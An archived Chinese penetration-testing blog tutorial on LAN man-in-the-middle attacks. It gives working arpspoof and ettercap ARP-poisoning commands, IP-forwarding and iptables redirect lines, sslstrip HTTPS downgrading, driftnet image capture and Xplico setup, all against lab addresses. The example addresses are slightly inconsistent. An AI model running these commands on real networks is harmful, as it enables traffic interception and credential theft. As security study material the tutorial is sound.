---
title: 中间人攻击
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/01/13/%E4%B8%AD%E9%97%B4%E4%BA%BA%E6%94%BB%E5%87%BB
published_at: '2024-01-13'
archived_at: '2026-12-29'
category: 13-network-system
tags:
- 渗透测试
summary: '中间人攻击-ARP欺骗arpspoof语法格式： 12345arpspoof [options] host #-i interface 指定接口 #-t target 指定ARP欺骗的目标 #-r 双向欺骗 与-t一起使用
  #host 指定拦截包的主机 通常网关 开启路由转发： 12echo 1 > /proc/sys...'
license: 版权归原作者所有
content_hash: sha256:cd164aff21bdde4067bf76ad88327ae5a2ab801a83129f000ef75d2ed930bb85
---

> **原文标题**：中间人攻击
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/01/13/%E4%B8%AD%E9%97%B4%E4%BA%BA%E6%94%BB%E5%87%BB>
> **发布日期**：2024-01-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 中间人攻击-ARP欺骗

## arpspoof

语法格式：

```bash
arpspoof [options] host
    #-i interface 指定接口
    #-t target 指定ARP欺骗的目标
    #-r 双向欺骗 与-t一起使用
    #host 指定拦截包的主机 通常网关
```

开启路由转发：

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
cat /proc/sys/net/ipv4/ip_forward #输出1时成功开启
```

查看攻击主机和目标主机ARP缓存表，得到网关信息：

```bash
arp
```

举例：攻击主机IP为192.168.29.134，MAC为00:0c:29:79:95:9e；目标主机IP为192.168.29.134，MAC为00:0c:29:6c:5d:69；网关IP为192.168.29.2，MAC为00:50:56:f1:40:cb。

分别对目标主机和网关实施ARP攻击：

```bash
arpspoof -i eth0 -t 192.168.29.135 192.168.29.2
arpspoof -i eth0 -t 192.168.29.2 192.168.29.135
```

也可以用一个命令完成：

```bash
arpspoof -i eth0 -t 192.168.29.135 -r 192.168.29.2
```

## Ettercap

过时了…玩玩可以，实战用Bettercap。

启动图形界面：

```bash
ettercap -G
```

先Unified sniffing，再Scan for hosts，打开Hosts list查看主机列表，选中两个主机分别Add to Target1、Add to Target2，选择Start sniffing。

启动ARP注入攻击选择ARP poisoning，勾选Sniff remote connections复选框。

停止需要Stop sniffing和Stop mitm attack(s)。

下面介绍命令行用法：

```bash
ettercap [options] [target1] [target2]
    #-i 选择网络接口 默认第一个eth0
    #-M --mitm <METHOD:ARGS> 中间人攻击 remote双向 oneway单向
    #-T --text 使用文本模式
    #-q --quiet 不显示包内容
    #-P <plugin> 加载的插件
```

对目标主机192.168.29.136实施中间人攻击：

```bash
ettercap -Tq -M arp:remote /192.168.29.136// /192.168.29.2//
```

当嗅探到数据包时输出。

### Wireshark

略。

### driftnet

实施中间人攻击后捕获图片：

```bash
driftnet [options]
    #-b 捕获到图片时发出嘟嘟声
    #-i interface 指定监听接口
    #-f file 读取指定pcap包中的图片
    #-a 后台模式 捕获的图片保存到目录中 屏幕不显示
    #-m number 指定保存图片的数目
    #-d directory 保存捕获到的图片的临时目录 退出后将被删除
    #-x prefix 指定保存的前缀名 默认driftnet-
```

ettercap实施中间人攻击：

```bash
ettercap -Tq -M arp:remote /192.168.29.135// /192.168.29.2//
```

driftnet开始监听：

```bash
driftnet -i eth0 -d /root/image
```

## SSLStrip

HTTP数据可直接监听，HTTPS需要先解密。

开启路由转发：

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
```

将所有HTTP数据导入到10000端口：

```bash
iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 10000
```

使SSLStrip监听10000端口，获取信息：

```bash
sslstrip -a -l 10000
```

当前目录下会创建一个日志文件，监控它：

```bash
tail -f sslstrip.log
```

中间可能混杂着python语法报错，不用理会。

再进行ARP欺骗攻击：

```bash
ettercap -Tq -M arp:remote /192.168.29.135// /192.168.29.2//
```

## Xplico

捕获到数据包后，对数据进行快速分析。

启动：

```bash
service xplico start
service apache2 start
netstat -pantul | grep 9876 #当apache2在监听时启动成功
```

访问[http://IP:9876/，默认用户名密码都是xplico。](http://ip:9876/%EF%BC%8C%E9%BB%98%E8%AE%A4%E7%94%A8%E6%88%B7%E5%90%8D%E5%AF%86%E7%A0%81%E9%83%BD%E6%98%AFxplico%E3%80%82)

不知道啥原因打不开登录界面，摆烂了…
